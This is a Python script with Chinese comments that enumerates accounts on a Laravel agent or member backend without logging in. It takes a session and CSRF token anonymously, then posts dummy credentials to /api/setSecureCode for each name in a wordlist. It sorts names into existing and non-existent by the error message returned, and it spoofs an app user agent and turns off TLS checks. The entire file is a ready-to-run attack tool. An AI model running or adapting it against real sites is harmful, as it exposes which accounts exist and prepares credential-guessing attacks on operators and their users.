#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# Laravel 代理/会员后台 /api/setSecureCode 完全免登录账号存在性枚举
# 用法: python setsecurecode_enum.py <base_url> users.txt [--rate 1.0]
# 依赖: requests
# 判据: message = "用户不存在" -> NOT_EXIST ; "用户账号或密码错误" -> EXISTS
# 前置: 无需任何账号；先匿名 GET / 拿 PHPSESSID + XSRF-TOKEN（cookie 值需 urldecode 后放进 X-XSRF-TOKEN 头）
import sys, time, urllib.parse, requests, urllib3
urllib3.disable_warnings()

BASE = sys.argv[1].rstrip('/') if len(sys.argv) > 1 else 'https://dl.example.com'
USERFILE = sys.argv[2] if len(sys.argv) > 2 else 'users.txt'
RATE = 1.0
if '--rate' in sys.argv:
    RATE = float(sys.argv[sys.argv.index('--rate') + 1])

MSG_NO_USER  = '\u7528\u6237\u4e0d\u5b58\u5728'          # 用户不存在
MSG_PW_WRONG = '\u7528\u6237\u8d26\u53f7\u6216\u5bc6\u7801\u9519\u8bef'  # 用户账号或密码错误，请重试

UA = 'okhttp/4.12.0'   # 原探针用的 App UA；浏览器场景可换 Chrome UA

s = requests.Session()
s.headers.update({'User-Agent': UA, 'Accept': 'application/json, text/plain, */*'})
s.verify = False

# 1) 一次匿名 GET 建立会话并取 CSRF token
s.get(BASE + '/', timeout=20)
xsrf = None
for c in s.cookies:
    if c.name.upper() == 'XSRF-TOKEN':
        xsrf = urllib.parse.unquote(c.value)
if xsrf:
    s.headers['X-XSRF-TOKEN'] = xsrf
s.headers['Content-Type'] = 'application/json'
print('[i] cookie: %s  xsrf: %s' % (','.join(c.name for c in s.cookies), (xsrf or 'NONE')[:12] + '...'))


def probe(username):
    body = {'username': username, 'password': 'xx',
            'secure_code': '1234', 'cfm_sc': '1234', 'cfm_username': username}
    try:
        r = s.post(BASE + '/api/setSecureCode', json=body, timeout=20)
        msg = str(r.json().get('message', ''))
    except Exception as e:
        return 'ERROR', str(e)[:80]
    if MSG_NO_USER in msg:
        return 'NOT_EXIST', msg
    if MSG_PW_WRONG in msg:
        return 'EXISTS', msg
    return 'UNKNOWN', msg[:120]


if __name__ == '__main__':
    users = [x.strip() for x in open(USERFILE, encoding='utf-8')
             if x.strip() and not x.startswith('#')]
    hits = []
    for u in users:
        tag, msg = probe(u)
        if tag == 'EXISTS':
            hits.append(u)
        print('%-24s %-10s %s' % (u, tag, msg))
        time.sleep(RATE)
    print('\n[+] EXISTS (%d): %s' % (len(hits), ','.join(hits)))